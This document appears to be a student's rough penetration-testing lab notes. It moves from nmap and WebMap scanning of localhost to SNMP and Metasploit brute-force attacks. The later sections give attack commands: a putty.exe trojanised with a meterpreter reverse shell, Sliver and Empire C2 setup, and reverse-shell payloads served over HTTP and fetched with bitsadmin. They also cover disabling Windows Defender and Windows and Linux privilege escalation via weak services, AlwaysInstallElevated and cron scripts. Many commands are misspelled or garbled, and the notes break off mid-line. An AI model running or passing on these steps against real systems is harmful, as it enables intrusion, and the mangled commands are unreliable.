# 1. Network Scanning and Service Enumeration Using Nmap

## 1.1 Host Discovery

```bash
nmap -sn localhost
```

## 1.2 Service Version Detection

```bash
nmap -sV localhost
```

## 1.3 Operating System Detection

```bash
sudo nmap -O localhost
```

## 1.4 Nmap Scripting Engine (NSE)

List installed NSE scripts.

```bash
ls /usr/share/nmap/scripts/
```

## 1.5 HTTP Enumeration

Retrieve the HTTP page title.

```bash
nmap --script=http-title localhost
```

Retrieve HTTP response headers.

```bash
nmap --script=http-headers localhost
```

## 1.6 FTP Enumeration

Identify the FTP service version.

```bash
nmap -sV -p 21 localhost
```

## 1.7 SMB Enumeration

Display SMB OS discovery script information.

```bash
nmap --script-help smb-os-discovery
```

---

# 2. WebMap Setup and Enumeration

## 2.1 Install Docker

```bash
sudo apt install docker.io
```

## 2.2 Enable and Start Docker

```bash
sudo systemctl enable --now docker
```

## 2.3 Create the WebMap Directory

```bash
mkdir -p /tmp/webmap
```

## 2.4 Run the WebMap Container

```bash
sudo docker pull reborntc/webmap
sudo docker run -d \
    --name webmap \
    -h webmap \
    -p 127.0.0.1:8000:8000 \
    -v /tmp/webmap:/opt/xml \
    reborntc/webmap
```

## 2.5 Generate the Nmap XML Report

```bash
nmap -sT -sV -oX /tmp/webmap/myscan.xml localhost
```

## 2.6 Generate the WebMap Token

```bash
sudo docker exec -it webmap /root/token
```

## 2.7 Access the WebMap Dashboard

```text
http://localhost:8000
```

---

# 3. SNMP Enumeration and Information Disclosure

## 3.1 Configure SNMP on Windows 7

1. Open Control Panel.
2. Select Programs and Features.
3. Select Turn Windows Features On or Off.
4. Enable Simple Network Management Protocol (SNMP).
5. Press `Win + R`.
6. Enter `services.msc`.
7. Select SNMP Service.
8. Open Properties → Security.
9. Add a unique community name.
    comunity name public
   comunity string read write
11. Set Community Rights to READ write
12. Select Accept SNMP Packets from any hosts
13. Add the authorized management host.
14. Restart the SNMP Service.

## 3.2 SNMP Port Verification on Kali Linux

Check UDP port 161.

```bash
sudo nmap -sU -p 161 localhost
```

Detect the SNMP service version.

```bash
sudo nmap -sU -sV -p 161 localhost
```

## 3.3 Install SNMP Utilities

```bash
sudo apt install snmp snmp-mibs-downloader
```

## 3.4 Download SNMP MIBs

```bash
sudo download-mibs
```

## 3.5 Configure SNMP MIBs

Open the SNMP configuration file.

```bash
sudo nano /etc/snmp/snmp.conf
```

Comment out the existing MIB entry.

```text
# mibs :
```

Add the following MIB definitions.

```text
mibs +SNMPv2-MIB:SNMPv2-SMI:SNMPv2-TC
```

## 3.6 Verify SNMP MIB Configuration

```bash
snmptranslate -On SNMPv2-MIB::sysUpTime.0
```

```cmd
msfconsole
search snmp_set
use 0
show options
set oid  <?(google serch oid hostname snmp>
run
hostname
```
##   brute force attack
```bash
BRUTE FORCE ATTACk
creat 2 files username  and password .txt formate
for ftp 
msfconsole 
>search ftp_login
>use 0
for ssh
>use 0
>ssh_login
for telnet 
>use 1
>set rhost ip
>set USER_FILE/root/user.txt
>set PASS_FILE/root/password.txt
set STOP_NO_SUCCESS true
run
```
```bash
HTTP TUNNELING
apt install http tunnel , ufw , open_ssh-server -yy
ssh victimuser@victeamip
sudo ufw enable 
sudo ss -tnlp | grep 22
sudo ufw deny 22/tcp
sudo ufw allow 8080/tcp
## attcher machene
htc -F 3333 ip:8080
## in victeam machane
hts -F localhost:22 8080
## attcher machnae 
ssh -p 3333 user@ip
###FOR WINDOWS
sudo apt install golang-go
install chisel from github curl comand
/usr/local/bin/chisel
chisel server --port 8080 --reverse
## in windows steps
sercah - win sequrity - virus and thret protection off
go to browser serch 
chisel - download latest version
go to c://drive - creat tools folder and paste it 
cd tools
chisel.exe client <kali ip>:8080 R:8080:local host:3389
new cmd c:/windows/system32/config term servise ............
##in kali
apt install reminia
open - rdp - localhost:8888 - serch 
```
```bash
in kali install putty.exe
msfvenom -a x64 --platform windows -x putty.exe -k -p windows/x64/meterpeter/reverse_tcp LHOST=  LPORT=9999 -f exe -o putty1.exe
python3 -m http.server 8080
download in windows
msfvenom 
use /exploit/multi/handler
set payload /windows/x64/meterpreter/revers_tcp
set LHOST
set LPORT
run
------------------------------
#####using selver
apt installl selver -y
jobs
silver >mtls LHOST 0.0.0.0 lport 5555
selver > genarate --mtls ip:port --os windows --arch amd64 --save /home/kali/download
python3 -m http.server:8080
download in windows and run 
sessions
use sesion <id>
apt install powershell-empire -y
powershell -empire server 
git clone --recursive https://......./empire.git
sudo chown -R kali /home/kali/.config/empire /home/kali/.local/share/empire
./setup.sh
.ps-empire server --clean
.ps-empire server
open http://
empireadmin
password123
creat - http-test bind 0.0.0.0
stagers -... download 
```
```bash
##  netbios samba nfs 
sudo spt install enum4linux sambaclient nfscommon
nmap -p 137 138 134 victim ip
namp -sU -p 137 --script=nfs_stat ip
enum4linux_ng -A ip
#samba
nmap -p 139 445 ip
nmap -p 445 --script=samba-os-discovery ip 
sambaclient -L ip -N
enum4linux -U ip
##  nfs 
nmap -p 111 2049 ip -sV
showmount -e ip
--script=nfs_show-mount
```
```bash
c:/windows/system32>wmic
Set-MpPreference -DisableRealtimeMonitoring $true
mkdir "c:\programe\files\vulservice" 
echo@echo off> "c:\pograme file\vuln service\legit.bat
se.exe creat vuln sve binpath="c:/programe file\vuln service\legit.exe" start=auto
icacls "c:/programe files \vuln service" /grant "everyone:(01)(CI)F"
run as admin_______________
reg add HKLM\software\policies\microsoft\windows\installer \v AlwayasInstallElevaled /t REG-DOWNLOAD /d 1 /f 
msfvenom -p windows/x64/shell -reverse_tcp LHOST-ip LPORT=4445 -f exe -o payload.exe
ptyhon3 -m http.server 8080
terminal 2
nc -lvnp 4445
in win 10
net user student1 password123 /add
net localgroup user student1 /add
open browser download payload and run
wmic afe list bnef
in kali
wmic afe list bnef
in win 10
wmic service lists brief
wmic product get name,version
wmic process list brief
wmic os get caption,version,buildnumber
wmic service getname,pathname,statemode | findir /i "auto"
icaelc "c:/programe Files/vulnservice" 
reg queary HULKM\software\policies\microsoft\windows\installer /v AlwayesInstallElvated 
Add-mappreFerence Exclusionpath "c:/users/public"
Add-mapperfetures /ExclutionExtantion
net-mapperfetures /select_object:ExclusionExtansion"
BITSADMIN  
in kali 
bitsadmin /transfer my_job /download /prority FORGROUND http://ip:8080/payload.exe c:/user/public/playground.exe
copy c:/userx/public/playground.exe
new terminal 
nc -lnvp 4445
previous terminal 
wmic service where name="valnsve" start service
wmic process callcreat c:/programefiles/vulnservice/legit.exe
windows/system32 cd .. cd ..
##LINUX PREVELIAGE ESCALATION
vim /usr/local/bin/cleanup.sh
#!/bin/bash
echo "$(date): cleanup script started ">>/tmp/cleanup.log
find /tmp -name ".log" -mtime+7_delete 2>/dev/null
echo "$(date): cleanup complete ">>/tmp/cleanup.log
wq
chmod +x /usr/local/bin/cleanup.sh
crontab -e 
***** /user/local/bin/cleanup.sh 
ctrl+s ctrls x
crontab -l
remove  the bash file add payload
eco"#!bin/bash">

```


